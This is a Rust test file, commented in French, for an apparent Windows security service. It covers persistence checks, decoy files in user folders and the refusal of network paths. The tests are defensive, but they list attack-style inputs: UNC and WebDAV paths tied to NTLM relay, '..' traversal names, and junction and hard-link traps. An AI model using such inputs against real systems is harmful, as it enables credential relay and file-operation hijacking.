    let _ = std::process::Command::new("cmd.exe").arg("/c").arg("rmdir").arg(&jonction).output();
    let _ = std::fs::remove_dir_all(&d);
    // Contrôle du source : plus aucun accès qui suit un lien dans la résolution et l'évaluation
    let p = include_str!("persistance.rs");
    for debut in ["pub fn cible(", "pub(crate) fn evaluer(", "pub(crate) fn evaluer_entree("] {
        let i = p.find(debut).unwrap_or_else(|| panic!("{debut} introuvable"));
        let corps = &p[i..i + p[i..].find("\n}").expect("fin de fonction")];
        assert!(!corps.contains(".is_file()") && !corps.contains(".exists()"), "{debut} suit encore un lien");
    }
}

/// Seconde relecture et second audit de #336 : recherche d'un nom relatif (jonction du PATH passée, lien du nom retenu à
/// défaut) et réponse « Autre » jamais suivie d'une lecture de signature (S336-11)
#[test]
fn audit_d_5_nom_relatif_et_acces_refuse() {
    use crate::natif::Presence;
    use crate::persistance::{resoudre, signataire_de_cible};
    let dossiers = || [r"C:\Windows\System32", r"C:\Java\javapath", r"C:\Windows"].into_iter().map(String::from);
    let lisible = |c: &str| c.starts_with(r"C:\");
    // Dossier du PATH derrière une jonction (lui-même ou un parent) : le vrai fichier plus loin est retenu
    for lien in [r"C:\Java\javapath", r"C:\Java"] {
        let presence = |c: &str| if c.eq_ignore_ascii_case(r"C:\Windows\explorer.exe") { Presence::Fichier }
            else if c.starts_with(r"C:\Java") { Presence::Detourne(lien.into()) } else { Presence::Absent };
        assert_eq!(resoudre("explorer.exe", dossiers(), &lisible, &presence).as_deref(), Some(r"C:\Windows\explorer.exe"), "{lien}");
        assert_eq!(resoudre("absent.exe", dossiers(), &lisible, &presence), None, "{lien} : nom absent jamais « trouvé »");
    }
    // Lien posé dans le nom : retenu à défaut, jamais avant un vrai fichier
    let presence = |c: &str| if c.contains(r"\l\") { Presence::Detourne(r"C:\Users\u\l".into()) } else { Presence::Absent };
    let r = resoudre(r"..\..\Users\u\l\outil.exe", dossiers(), &lisible, &presence);
    assert!(r.as_deref().is_some_and(|x| x.ends_with(r"\l\outil.exe")), "{r:?}");
    // Chemin du nom interdit au service : retenu à défaut (sinon la remarque disparaîtrait)
    let presence = |c: &str| if c.contains(r"\d\") { Presence::Autre } else { Presence::Absent };
    assert!(resoudre(r"..\..\Users\u\d\outil.exe", dossiers(), &lisible, &presence).is_some());
    // Dossier réseau du PATH : jamais consulté
    let consulte = std::cell::Cell::new(false);
    let reseau = |_: &str| { consulte.set(true); Presence::Fichier };
    assert_eq!(resoudre("x.exe", [r"\\h\p".to_string()].into_iter(), &lisible, &reseau), None);
    assert!(!consulte.get());
    // Extension ajoutée avant le nom tel quel ; un dossier du même nom n'est pas lancé, la recherche continue
    let presence = |c: &str| if c.ends_with(r"System32\com.exe") { Presence::Fichier } else { Presence::Autre };
    assert_eq!(resoudre("com", dossiers(), &lisible, &presence).as_deref(), Some(r"C:\Windows\System32\com.exe"));
    let presence = |c: &str| if c == r"C:\Windows\com" { Presence::Fichier } else if c == r"C:\Windows\System32\com" { Presence::Autre } else { Presence::Absent };
    assert_eq!(resoudre("com", dossiers(), &lisible, &presence).as_deref(), Some(r"C:\Windows\com"), "dossier homonyme passé");
    // Lien ou refus posé dans un nom à séparateur : jamais supplanté par un fichier d'un autre dossier du PATH (relecture, B2)
    for premier in [Presence::Detourne(r"C:\Windows\tracing\l".into()), Presence::Autre] {
        let presence = |c: &str| if c.starts_with(r"C:\Windows\System32\..\tracing") { premier.clone() }
            else if c.starts_with(r"C:\Windows\..\tracing") { Presence::Fichier } else { Presence::Absent };
        let r = resoudre(r"..\tracing\l\x.exe", dossiers(), &lisible, &presence);
        assert!(r.as_deref().is_some_and(|x| x.starts_with(r"C:\Windows\System32\")), "{premier:?} : {r:?}");
    }
    // Comparaison au dossier du PATH : casse ignorée, frontière de nom respectée, « .. » développé
    for (d, lien, passe) in [(r"C:\JAVA\javapath", r"c:\java", true), (r"C:\Java2\bin", r"C:\Java", false), (r"C:\a\..\Java\bin", r"C:\Java", true)] {
        // Rien d'autre à trouver : passé (None) si le lien est le dossier ou un parent, retenu à défaut sinon
        let presence = |_: &str| Presence::Detourne(lien.into());
        let r = resoudre("explorer.exe", [d.to_string()].into_iter(), &lisible, &presence);
        assert_eq!(r.is_none(), passe, "{d} / {lien} : {r:?}");
    }
    // Signature lue pour un fichier seulement
    for (p, attendu, lue_attendue) in [(Presence::Fichier, "É", true), (Presence::Absent, "?", false), (Presence::Lien, "", false),
                                       (Presence::Detourne("x".into()), "", false), (Presence::Autre, "", false)] {
        let mut lue = false;
        let s = signataire_de_cible(r"C:\x\y.exe", &lisible, &|_| p.clone(), &mut |_| { lue = true; "É".into() });
        assert!(s == attendu && lue == lue_attendue, "{p:?} : {s}");
    }
}

/// Audit du 2026-11-23, A-5-2 : un chemin réseau n'est jamais ouvert par le service (SYSTEM = compte machine, NTLM
/// relayable) ; lettre de lecteur local fixe seulement
#[test]
fn audit_a_5_2_aucun_chemin_reseau_lu_en_systeme() {
    use crate::natif::lisible_en_systeme_avec as l;
    // C: fixe, E: amovible, D: CD-ROM, R: disque en mémoire (locaux, admis : relecture de #277) ; Z: lecteur réseau (mappé),
    // X: type inconnu, Y: absent pour SYSTEM
    let types = |r: &str| match r { "C:\\" => 3, "Z:\\" => 4, "E:\\" => 2, "D:\\" => 5, "R:\\" => 6, "X:\\" => 0, _ => 1 };
    assert!(l(r"E:\outil.exe", &types) && l(r"D:\setup.exe", &types) && l(r"R:\outil.exe", &types), "lecteurs locaux non fixes admis");
    assert!(l(r"C:\Users\a\outil.exe", &types));
    assert!(l(r"c:\users\a\outil.exe", &types), "casse de la lettre");
    assert!(l(r"\\?\C:\Users\a\outil.exe", &types), "préfixe long d'un chemin local");
    for refuse in [r"\\hote\partage\outil.exe", r"\\hote@80\DavWWWRoot\outil.exe", r"\\hote@SSL@443\d\outil.exe", r"\\?\UNC\hote\p\outil.exe",
                   r"\\.\C:\outil.exe", r"\??\C:\outil.exe", r"Z:\outil.exe", r"X:\outil.exe", r"Y:\outil.exe", "C:outil.exe", "C:", "",
                   "/hote/partage/outil.exe", r"\outil.exe", r"\\?\Volume{0123}\outil.exe"] {
        assert!(!l(refuse, &types), "{refuse}");
    }
    assert!(crate::natif::lisible_en_systeme(&std::env::current_exe().unwrap().to_string_lossy()));
    // Lecture à échéance : rien n'est lancé pour un chemin réseau, réponse immédiate « rien lu » (non signé)
    let lance = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let l2 = lance.clone();
    let t = std::time::Instant::now();
    let r = crate::natif::lecture_fichier("signature", r"\\192.0.2.1\p\outil.exe", move || { l2.store(true, std::sync::atomic::Ordering::SeqCst); Some("Éditeur".into()) });
    assert_eq!(r, Ok(None));
    assert!(!lance.load(std::sync::atomic::Ordering::SeqCst) && t.elapsed() < std::time::Duration::from_secs(1));
    assert_eq!(crate::natif::signataire_a_echeance(r"\\192.0.2.1@80\DavWWWRoot\outil.exe"), Ok(None));
    assert_eq!(crate::natif::catalogue_a_echeance(r"\\?\UNC\192.0.2.1\p\outil.exe"), Ok(false));
    assert!(crate::natif::identite_fichier(r"\\192.0.2.1\p\outil.exe").is_none() && crate::natif::cle_signature(r"\\192.0.2.1\p\outil.exe").is_none());
    assert!(crate::reponse::origine(r"\\192.0.2.1\p\outil.exe").is_none());
    // S277-03 : pilotes et quarantaine, refus clair sans accès
    let e = crate::reponse::mettre_en_quarantaine(r"\\192.0.2.1\p\outil.exe", "essai").unwrap_err();
    assert!(e.contains("lecteur local"), "{e}");
    assert!(crate::hygiene::pilote_vulnerable(std::path::Path::new(r"\\192.0.2.1\p\pilote.sys")).is_none());
    let connus: std::collections::HashSet<String> = ["00".repeat(32)].into();
    assert!(crate::hygiene::pilotes_vulnerables(vec![r"\\192.0.2.1\p\pilote.sys".into()], &connus, &mut Default::default()).is_empty());
    assert!(t.elapsed() < std::time::Duration::from_secs(2), "aucune tentative de connexion");
    let h = include_str!("hygiene.rs");
    let d = h.find("fn pilotes_declares(").unwrap();
    assert!(h[d..].find("lisible_en_systeme").unwrap() < h[d..].find("p.is_file()").unwrap(), "pilote déclaré testé avant tout accès");
}

/// Audit de #277, S277-04 : un lien (jonction, lien symbolique) dans le chemin n'est jamais traversé pour lire l'identité
/// ni pour une lecture à échéance : il pourrait mener à un partage réseau. Jonction locale ici (un lien symbolique vers un
/// partage demande un privilège que les tests n'ont pas)
#[test]
fn audit_s277_04_lien_du_chemin_jamais_traverse() {
    let d = std::env::temp_dir().join(format!("d4t-s27704-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join("vrai")).unwrap();
    std::fs::write(d.join("vrai").join("outil.exe"), b"MZ essai").unwrap();
    jonction(&d.join("j"), &d.join("vrai"));
    let direct = d.join("vrai").join("outil.exe").to_string_lossy().to_string();
    let par_lien = d.join("j").join("outil.exe").to_string_lossy().to_string();
    assert!(crate::natif::identite_fichier(&direct).is_some());
    assert!(crate::natif::identite_fichier(&par_lien).is_none(), "jonction traversée");
    assert!(crate::natif::cle_signature(&par_lien).is_none());
    let lance = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let l2 = lance.clone();
    assert_eq!(crate::natif::lecture_fichier("essai lien", &par_lien, move || { l2.store(true, std::sync::atomic::Ordering::SeqCst); Some("x".into()) }), Ok(None));
    assert!(!lance.load(std::sync::atomic::Ordering::SeqCst), "lecture lancée à travers le lien");
    assert_eq!(crate::natif::lecture_fichier("essai direct", &direct, || Some("x".into())), Ok(Some("x".into())));
    let _ = std::fs::remove_dir(d.join("j"));
    let _ = std::fs::remove_dir_all(&d);
}

/// Un seul fil bloqué à la fois ; la garde se libère quand il finit
#[test]
fn avec_echeance_unique_borne_les_fils() {
    use crate::commun::avec_echeance_unique as u;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Duration;
    static GARDE: AtomicBool = AtomicBool::new(false);
    static LANCE: AtomicBool = AtomicBool::new(false);
    assert_eq!(u(&GARDE, Duration::from_millis(20), || std::thread::sleep(Duration::from_millis(400))), None);
    assert_eq!(u(&GARDE, Duration::from_secs(1), || LANCE.store(true, Ordering::SeqCst)), None);
    assert!(!LANCE.load(Ordering::SeqCst), "pas de second fil tant que le premier tourne");
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(u(&GARDE, Duration::from_secs(5), || 7), Some(7), "garde libérée");
}

#[test]
fn avec_echeance_ne_reste_pas_bloque() {
    use crate::commun::avec_echeance;
    use std::time::{Duration, Instant};
    let t = Instant::now();
    assert_eq!(avec_echeance(Duration::from_millis(50), || std::thread::sleep(Duration::from_secs(5))), None);
    assert!(t.elapsed() < Duration::from_secs(2));
    assert_eq!(avec_echeance(Duration::from_secs(5), || 7), Some(7));
    let s = include_str!("relance.rs");
    assert!(s.contains("avec_echeance(std::time::Duration::from_secs(60), move || ecarter_precree"), "S103-01 : retrait sans échéance");
    let p = include_str!("persistance.rs");
    assert!(p.contains("taches_a_echeance(&mut l);"), "S103-04 : relevé sans échéance");
}

/// D3 : ni adoucie ni apprise ; S103-04 : collecte critique pour SAN-001
#[test]
fn taches_anomalie_signal_fort() {
    let e = crate::commun::EntreeDemarrage {
        categorie: "Tâche planifiée".into(),
        nom: r"\boucle".into(),
        anomalie: true,
        commande: format!("{}lien non suivi", crate::persistance::ANOMALIE_TACHES),
        signataire: "?".into(),
        remarque: crate::persistance::REMARQUE_ANOMALIE_TACHES.into(),
        ..Default::default()
    };
    let a = crate::persistance::alerter(&e, "NOUVEAU démarrage automatique");
    assert_eq!(a.niveau, "Alerte");
    assert!(crate::apprentissage::signal_fort(&a));
    assert!(crate::sante::CRITIQUES.contains(&crate::collectes::Collecte::Persistance));
}

/// Une anomalie du dossier lève au niveau Alerte, quel que soit le nom posé, même sous \Microsoft\Windows
#[test]
fn taches_anomalie_jugee_suspecte() {
    let e = crate::commun::EntreeDemarrage {
        categorie: "Tâche planifiée".into(),
        nom: r"\Microsoft\Windows\boucle".into(),
        anomalie: true,
        commande: format!("{}lien non suivi", crate::persistance::ANOMALIE_TACHES),
        signataire: "?".into(),
        ..Default::default()
    };
    assert!(crate::persistance::evaluer(&e).contains("élément anormal"));
}

/// Jonction (pas besoin d'élévation) `lien` → `cible`
fn jonction(lien: &std::path::Path, cible: &std::path::Path) {
    let s = std::process::Command::new("cmd").args(["/c", "mklink", "/J"]).arg(lien).arg(cible).output().unwrap();
    assert!(s.status.success(), "mklink /J : {}", String::from_utf8_lossy(&s.stderr));
}

/// Revue de sécurité : les leurres sont posés, lus et retirés dans les dossiers de l'utilisateur, qu'il contrôle.
/// Tout passe par un handle ouvert sans suivre de lien, chemin final vérifié : un dossier du profil remplacé par
/// une jonction vers un autre dossier (canari) est refusé, et rien n'y est créé, lu ni supprimé
#[test]
fn leurres_par_handle_jamais_a_travers_un_lien() {
    use crate::hygiene::{creer_leurre, empreinte_verifiee, retirer_leurre};
    let d = dossier_test("leurres-liens");
    let canari = d.join("canari");
    std::fs::create_dir_all(&canari).unwrap();
    std::fs::write(canari.join("0 Factures 1234.docx"), b"fichier du canari").unwrap();
    let avant = contenu_dossier(&canari);
    // Profil piégé : Documents est une jonction vers le canari
    let piege = d.join("piege");
    std::fs::create_dir_all(&piege).unwrap();
    jonction(&piege.join("Documents"), &canari);
    let par_le_lien = piege.join("Documents").join("0 Factures 1234.docx");
    assert!(!retirer_leurre(&par_le_lien), "retrait à travers une jonction : refusé");
    assert!(creer_leurre(&piege.join("Documents").join("0 Nouveau 5678.docx")).is_err(), "création à travers une jonction : refusée");
    assert!(empreinte_verifiee(&par_le_lien).is_none(), "lecture à travers une jonction : refusée");
    assert_eq!(contenu_dossier(&canari), avant, "canari modifié");
    assert_eq!(std::fs::read(canari.join("0 Factures 1234.docx")).unwrap(), b"fichier du canari");
    // Témoin : vrai dossier, tout fonctionne
    let vrai = d.join("vrai").join("Documents");
    std::fs::create_dir_all(&vrai).unwrap();
    let f = vrai.join("0 Contrat 4321.docx");
    creer_leurre(&f).unwrap();
    use std::os::windows::fs::MetadataExt;
    let attributs = std::fs::metadata(&f).unwrap().file_attributes();
    assert_eq!(attributs & 0x6, 0x6, "leurre caché et système");
    assert_eq!(empreinte_verifiee(&f), crate::hygiene::empreinte_fichier(&f), "empreinte lue par le handle vérifié");
    assert!(creer_leurre(&f).is_err(), "un leurre existant n'est jamais écrasé");
    assert!(retirer_leurre(&f) && !f.exists(), "retrait du vrai leurre");
    let _ = std::fs::remove_dir(piege.join("Documents"));
    let _ = std::fs::remove_dir_all(&d);
}

/// Revue de sécurité : plus aucune opération par chemin sur les leurres (suppression, écriture, attributs, audit
/// posé par PowerShell), ni dans hygiene.rs ni au nettoyage de la désinstallation ; profils lus dans ProfileList
#[test]
fn leurres_aucune_operation_par_chemin() {
    let hygiene = include_str!("hygiene.rs");
    let debut = hygiene.find("// ------------------------------------------------------------ leurres").unwrap_or(0);
    let fin = hygiene.find("// ------------------------------------------------------------ pilotes").unwrap_or(hygiene.len());
    let leurres = &hygiene[debut..fin];
    for interdit in ["fs::write(", "attrib.exe", "Set-Acl", "Get-Acl", ".exists()"] {
        assert!(!leurres.contains(interdit), "hygiene.rs (leurres) : opération par chemin {interdit}");
    }
    // Suppression par chemin admise seulement dans le dossier de données (protégé), jamais dans un profil
    for (i, _) in leurres.match_indices("fs::remove_file(") {
        assert!(leurres[i..].starts_with("fs::remove_file(commun::dossier()"), "hygiene.rs (leurres) : suppression par chemin hors du dossier de données");
    }
    let modeles = &hygiene[hygiene.find("fn retirer_leurres_modeles").unwrap()..debut];
    assert!(!modeles.contains("fs::remove_file(") && !modeles.contains("attrib.exe"), "profils modèles : retrait par chemin");
    let moniteur = include_str!("moniteur.rs");
    assert!(!moniteur.contains("fs::remove_file(&l.chemin)"), "nettoyage : retrait par chemin");
    assert_eq!(crate::hygiene::chemin_image_profil(r"%SystemDrive%\Users\marie", "C:"), std::path::PathBuf::from(r"C:\Users\marie"));
    assert_eq!(crate::hygiene::chemin_image_profil(r"D:\Profils\paul", "C:"), std::path::PathBuf::from(r"D:\Profils\paul"));
}

/// Audit du 2026-11-23, A-7-2 : emplacement réel de Documents, Images et Bureau d'après « User Shell Folders » de
/// l'utilisateur (sauvegarde OneDrive, redirection) ; variables développées avec le profil de CET utilisateur ; chemin
/// réseau, variable inconnue, chemin relatif ou « .. » : refusés (dossier par défaut gardé)
#[test]
fn a7_2_dossier_reel_des_leurres() {
    use crate::hygiene::{resoudre_dossier, DossierLeurre::*};
    use std::path::{Path, PathBuf};
    let profil = Path::new(r"C:\Users\marie");
    let od = Some(r"C:\Users\marie\OneDrive");
    assert_eq!(resoudre_dossier(Some(r"%USERPROFILE%\OneDrive\Documents"), profil, "Documents", None), Redirige(PathBuf::from(r"C:\Users\marie\OneDrive\Documents")));
    assert_eq!(resoudre_dossier(Some(r"%userprofile%\OneDrive\Bureau"), profil, "Desktop", None), Redirige(PathBuf::from(r"C:\Users\marie\OneDrive\Bureau")));
    assert_eq!(resoudre_dossier(Some(r"%OneDrive%\Images"), profil, "Pictures", od), Redirige(PathBuf::from(r"C:\Users\marie\OneDrive\Images")));
    assert!(matches!(resoudre_dossier(Some(r"%OneDrive%\Images"), profil, "Pictures", None), Refuse(_)), "%OneDrive% inconnu : jamais deviné");
    assert_eq!(resoudre_dossier(Some(r"D:\Mes documents"), profil, "Documents", None), Redirige(PathBuf::from(r"D:\Mes documents")));
    assert_eq!(resoudre_dossier(Some("D:/Photos/"), profil, "Pictures", None), Redirige(PathBuf::from(r"D:\Photos")));
    // Valeur absente, vide ou égale au dossier par défaut : dossier par défaut
    for v in [None, Some(""), Some("   "), Some(r"%USERPROFILE%\Documents"), Some(r"c:\users\MARIE\documents\")] {
        assert_eq!(resoudre_dossier(v, profil, "Documents", None), Defaut, "{v:?}");
    }
    // Refusés : partage réseau (le service SYSTEM n'y lit ni n'y écrit jamais), préfixes de périphérique, variables
    // inconnues ou non terminées, chemin relatif, « .. »
    for v in [r"\\serveur\partage\Documents", r"\\?\UNC\serveur\partage\Documents", r"\\?\C:\Users\marie\Documents", r"\\.\C:\Documents",
              "//serveur/partage/Documents", r"%HOMEDRIVE%%HOMEPATH%\Documents", r"%USERPROFILE\Documents", r"Documents", r"C:Documents",
              r"C:\Users\marie\..\paul\Documents", r"%USERPROFILE%\..\paul\Documents", "C:\\Users\\marie\\Doc\u{0}uments"] {
        assert!(matches!(resoudre_dossier(Some(v), profil, "Documents", od), Refuse(_)), "{v}");
    }
    // %OneDrive% lui-même réseau : refusé
    assert!(matches!(resoudre_dossier(Some(r"%OneDrive%\Images"), profil, "Pictures", Some(r"\\nas\onedrive")), Refuse(_)));
    torturer_texte(r"%USERPROFILE%\OneDrive\%OneDrive%\Documents", &mut |t| { let _ = resoudre_dossier(Some(t), profil, "Documents", od); });
    torturer_texte(r"%OneDrive%\Documents", &mut |t| { let _ = resoudre_dossier(Some(r"%OneDrive%\Documents"), profil, "Documents", Some(t)); });
}

/// A-7-2 et S268-01 : destination résolue hors du profil admise seulement sur un lecteur local fixe (DRIVE_FIXED, 3) jugé
/// par SYSTEM (lettre inconnue pour lui : refus) et dans un dossier dont l'utilisateur est propriétaire ; sous le
/// profil, toujours (la création reste par handle, chemin final vérifié)
#[test]
fn a7_2_destination_des_leurres_admise() {
    use crate::hygiene::destination_admise;
    use std::path::Path;
    let profil = Path::new(r"C:\Users\marie");
    let sid = "S-1-5-21-1-2-3-1001";
    let jamais = |_: &str| -> u32 { panic!("type de lecteur demandé pour un dossier du profil") };
    let personne = |_: &Path| -> Option<String> { panic!("propriétaire demandé pour un dossier du profil") };
    let a_elle = |_: &Path| Some("s-1-5-21-1-2-3-1001".to_string());
    assert!(destination_admise(Path::new(r"C:\Users\marie\OneDrive\Documents"), profil, sid, &jamais, &personne).is_ok());
    assert!(destination_admise(Path::new(r"c:\users\MARIE\OneDrive\Documents"), profil, sid, &jamais, &personne).is_ok());
    let fixe_d = |r: &str| if r.eq_ignore_ascii_case(r"D:\") { 3 } else { 0 };
    assert!(destination_admise(Path::new(r"D:\Documents"), profil, sid, &fixe_d, &a_elle).is_ok());
    // Lecteur fixe, mais dossier d'un autre propriétaire (dossier partagé inscriptible), propriétaire illisible, SID vide
    for p in [Some("S-1-5-32-544"), Some("S-1-5-21-1-2-3-1002"), None] {
        assert!(destination_admise(Path::new(r"D:\Commun"), profil, sid, &fixe_d, &|_: &Path| p.map(String::from)).is_err(), "{p:?}");
    }
    assert!(destination_admise(Path::new(r"D:\Documents"), profil, "", &fixe_d, &|_: &Path| Some(String::new())).is_err());
    // Lettre inconnue pour SYSTEM (lecteur mappé ou SUBST de la session : 1), amovible, réseau, CD, disque en mémoire
    for t in [0, 1, 2, 4, 5, 6] {
        assert!(destination_admise(Path::new(r"E:\Documents"), profil, sid, &|_: &str| t, &a_elle).is_err(), "type {t}");
    }
    // Préfixe trompeur : un autre profil n'est pas « sous le profil »
    assert!(destination_admise(Path::new(r"C:\Users\marie2\Documents"), profil, sid, &|_: &str| 2, &a_elle).is_err());
}

/// S268-01 : un leurre existant qui a plus d'un nom (lien dur vers un autre fichier) n'est ni audité ni suivi ; nombre
/// de liens lu par handle (essai sur un vrai lien dur) ; aucun nom de leurre dans journal.txt
#[test]
fn s268_01_leurre_lien_dur_refuse() {
    use crate::hygiene::leurre_existant_admis;
    assert!(leurre_existant_admis(Some(1)));
    for l in [None, Some(0), Some(2), Some(1024)] {
        assert!(!leurre_existant_admis(l), "{l:?}");
    }
    let d = dossier_test("leurre-lien-dur");
    let cible = d.join("cible.log");
    std::fs::write(&cible, b"fichier vise").unwrap();
    let leurre = d.join("0 Factures 1234.docx");
    let lire = |p: &std::path::Path| crate::natif::ouvrir_verifie(p, 0x80 | 0x0010_0000, 0x7, false).ok().and_then(|f| crate::natif::nombre_de_liens(&f));
    assert_eq!(lire(&cible), Some(1));
    std::fs::hard_link(&cible, &leurre).unwrap();
    assert_eq!(lire(&leurre), Some(2));
    assert!(!leurre_existant_admis(lire(&leurre)), "lien dur au nom d'un leurre : refusé");
    let _ = std::fs::remove_dir_all(&d);
    let h = include_str!("hygiene.rs").replace("\r\n", "\n");
    let p = &h[h.find("let noms = noms_leurres();").unwrap()..];
    let p = &p[..p.find("FICHIER_LEURRES, &liste").unwrap()];
    assert!(p.contains("let e = match poser_a_echeance(&f)") && !p.contains("poser_audit_verifie"), "liens contrôlés dans la pose sur un seul handle");
    let t = crate::hygiene::sans_profil(r"leurres : C:\Users\marie\OneDrive\Documents\0 Factures 1234.docx refusé (D:\Marie\0 FACTURES 1234.docx)",
        std::path::Path::new(r"C:\Users\marie"), std::path::Path::new(r"D:\Marie"), "0 Factures 1234.docx");
    assert!(!t.to_lowercase().contains("factures") && !t.to_lowercase().contains("marie"), "{t}");
}

/// S268-02 : au plus ANCIENS_MAX anciens emplacements suivis par profil et par leurre, les plus récents (en tête de liste)
#[test]
fn s268_02_anciens_emplacements_bornes() {
    use crate::hygiene::{borner_anciens, Leurre, ANCIENS_MAX};
    let l = |sid: &str, c: &str| Leurre { chemin: c.into(), empreinte: "e".into(), sid: sid.into() };
    let mut anciens: Vec<Leurre> = (0..5).map(|i| l("S-1-5-21-1", &format!(r"C:\D{i}\0 Devis 1234.docx"))).collect();
    anciens.push(l("S-1-5-21-1", r"C:\D9\0 IMG_5555.jpg"));
    anciens.push(l("S-1-5-21-2", r"C:\D9\0 Devis 1234.docx"));
    let (gardes, en_trop) = borner_anciens(anciens, ANCIENS_MAX);
    assert_eq!(ANCIENS_MAX, 3);
    assert_eq!(gardes.len(), 5, "3 du même leurre, plus un autre leurre et un autre profil");
    assert_eq!(en_trop.iter().map(|x| x.chemin.as_str()).collect::<Vec<_>>(), [r"C:\D3\0 Devis 1234.docx", r"C:\D4\0 Devis 1234.docx"]);
    assert!(gardes.iter().any(|x| x.chemin == r"C:\D0\0 Devis 1234.docx"), "le plus récent gardé");
}

/// S268-04 : nombre de liens, audit et empreinte sur UN SEUL handle (aucune réouverture par chemin entre le contrôle et
/// la pose de la SACL) ; issue transportée en texte par le lecteur à échéance, texte inattendu = illisible
#[test]
fn s268_04_pose_sur_un_seul_handle() {
    use crate::hygiene::{issue_pose, IssuePose};
    for i in [IssuePose::Suivi { empreinte: "ab".into(), audit: None }, IssuePose::Suivi { empreinte: "ab".into(), audit: Some("refus".into()) },
              IssuePose::Liens(Some(2)), IssuePose::Liens(None), IssuePose::Illisible] {
        let t = serde_json::to_string(&i).unwrap();
        assert_eq!(issue_pose(Some(&t)), i);
    }
    for t in [None, Some(""), Some("{"), Some(r#"{"Suivi":{"empreinte":3}}"#), Some("\"Autre\"")] {
        assert_eq!(issue_pose(t), IssuePose::Illisible, "{t:?}");
    }
    torturer_texte(r#"{"Suivi":{"empreinte":"ab","audit":null}}"#, &mut |t| { let _ = issue_pose(Some(t)); });
    // Câblage : la pose n'ouvre le leurre qu'une fois (poser_audit_par_handle) ; le contrôle des liens et l'empreinte
    // passent par ce handle
    let h = include_str!("hygiene.rs").replace("\r\n", "\n");
    let q = &h[h.find("fn poser_a_echeance(").unwrap()..];
    let q = &q[..q.find("\n}\n").unwrap()];
    assert_eq!(q.matches("poser_audit_par_handle(").count(), 1);
    assert!(q.contains("crate::natif::nombre_de_liens(h)") && q.contains("leurre_existant_admis(n)") && q.contains("empreinte_lue"), "{q}");
    assert!(!q.contains("ouvrir_verifie") && !q.contains("empreinte_verifiee") && !q.contains("liens_a_echeance"), "réouverture par chemin");
    let p = &h[h.find("let noms = noms_leurres();").unwrap()..];
    let p = &p[..p.find("FICHIER_LEURRES, &liste").unwrap()];
    let boucle = &p[..p.find("// Leurres d'un ancien emplacement").unwrap()];
    assert!(!boucle.contains("poser_audit_verifie") && !boucle.contains("liens_a_echeance(&f)") && boucle.matches("empreinte_a_echeance(&f)").count() == 1,
            "un seul contrôle de présence, puis la pose sur un seul handle");
    let n = include_str!("natif.rs").replace("\r\n", "\n");
    let a = &n[n.find("pub fn poser_audit_par_handle<").unwrap()..];
    let a = &a[..a.find("\n}\n").unwrap()];
    assert_eq!(a.matches("ouvrir_verifie(").count(), 1, "une seule ouverture");
    assert!(a.find("avant(&f)").unwrap() < a.find("poser_sacl(&f").unwrap() && a.find("poser_sacl(&f").unwrap() < a.find("apres(&mut f)").unwrap(),
            "contrôle, puis audit, puis lecture, sur le même handle");
}

/// S268-05 : un ancien emplacement repasse le contrôle des liens (un seul nom ou lecture hors délai : gardé ; absent :
/// oublié ; plusieurs noms : suivi abandonné, journalisé)
#[test]
fn s268_05_anciens_emplacements_controle_des_liens() {
    use crate::hygiene::{suite_ancien, SuiteAncien};
    use crate::natif::HorsDelai;
    assert_eq!(suite_ancien(Ok(Some(1))), SuiteAncien::Garder);
    assert_eq!(suite_ancien(Err(HorsDelai)), SuiteAncien::Garder);
    assert_eq!(suite_ancien(Ok(None)), SuiteAncien::Oublier);
    for n in [0, 2, 7] {
        assert_eq!(suite_ancien(Ok(Some(n))), SuiteAncien::Abandonner, "{n}");
    }
    let h = include_str!("hygiene.rs").replace("\r\n", "\n");
    let p = &h[h.find("// Leurres d'un ancien emplacement").unwrap()..];
    let p = &p[..p.find("borner_anciens(").unwrap()];
    assert!(p.contains("suite_ancien(liens_a_echeance(Path::new(&p.chemin)))") && p.contains("SuiteAncien::Abandonner => commun::journal("));
}

/// A-7-2 : bilan de la pose publié dans l'état de santé (« n posés sur m attendus ») ; une création en échec dans un
/// profil ouvert rend la collecte partielle ; aucun leurre suivi : indisponible ; sinon active (scénario 3a)
#[test]
fn a7_2_bilan_des_leurres() {
    use crate::collectes::Note;
    use crate::hygiene::BilanLeurres;
    let b = BilanLeurres { poses: 3, attendus: 3, ..Default::default() };
    assert_eq!(b.note(1), Note::Active);
    assert_eq!(b.texte(), "leurres : 3 posés sur 3 attendus");
    let b = BilanLeurres { poses: 2, attendus: 6, echecs: 1, sans_session: 1, refus: 1 };
    assert_eq!(b.note(2), Note::Partielle);
    let t = b.texte();
    assert!(t.starts_with("leurres : 2 posés sur 6 attendus") && t.contains("1 en échec") && t.contains("1 profil(s) sans session")
            && t.contains("1 dossier(s) redirigé(s) refusé(s)"), "{t}");
    assert_eq!(BilanLeurres { poses: 0, attendus: 3, ..Default::default() }.note(0), Note::Indisponible);
    // Leurres déjà suivis (pose précédente) sans nouvelle pose : la collecte reste lue
    assert_eq!(BilanLeurres::default().note(3), Note::Active);
}

/// A-7-2 : un leurre resté dans un ancien dossier (dossier redirigé ensuite) reste suivi tant qu'il existe, donc retiré
/// à la désinstallation ; le retrait se fait sous l'identité du propriétaire mémorisée avec le leurre
#[test]
fn a7_2_anciens_leurres_suivis_et_retires() {
    use crate::hygiene::{precedents_hors_cibles, Leurre};
    let l = |c: &str| Leurre { chemin: c.into(), empreinte: "e".into(), sid: "S-1-5-21-1-2-3-1001".into() };
    let precedents = vec![l(r"C:\Users\marie\Documents\0 Devis 1234.docx"), l(r"C:\Users\marie\OneDrive\Documents\0 Devis 1234.docx")];
    let cibles = vec![std::path::PathBuf::from(r"c:\users\marie\onedrive\documents\0 devis 1234.docx")];
    let gardes = precedents_hors_cibles(&precedents, &cibles);
    assert_eq!(gardes.len(), 1);
    assert_eq!(gardes[0].chemin, r"C:\Users\marie\Documents\0 Devis 1234.docx");
    let h = include_str!("hygiene.rs").replace("\r\n", "\n");
    let r = &h[h.find("pub fn retirer_leurres(").unwrap()..];
    let r = &r[..r.find("\n}").unwrap()];
    assert!(r.contains("retirer_leurre_du_profil(&l.sid"), "désinstallation : identité mémorisée avec le leurre");
    let m = include_str!("moniteur.rs");
    assert!(m.contains("hygiene::retirer_leurres(&leurres)"), "désinstallation : leurres des dossiers redirigés compris");
}

